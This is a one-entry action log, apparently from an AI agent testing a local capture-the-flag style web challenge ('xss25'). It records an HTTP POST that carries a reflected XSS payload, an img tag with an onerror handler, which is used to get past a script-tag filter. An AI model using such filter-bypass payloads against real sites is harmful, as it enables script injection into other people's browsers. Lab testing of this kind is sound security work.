# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试img标签onerror事件payload绕过script过滤

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, verify img onerror reflection and filter bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"onerror","method":"POST","post-params":"solution=\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32785/xss25"},"human_readable_thought":"测试img标签onerror事件payload绕过script过滤","identifier":"xss25_img_onerror_payload","next_movements":[{"content":"验证含大写XSS的Payload反射与执行","id":"xss_payload_validation","op":"doing"}]}
```

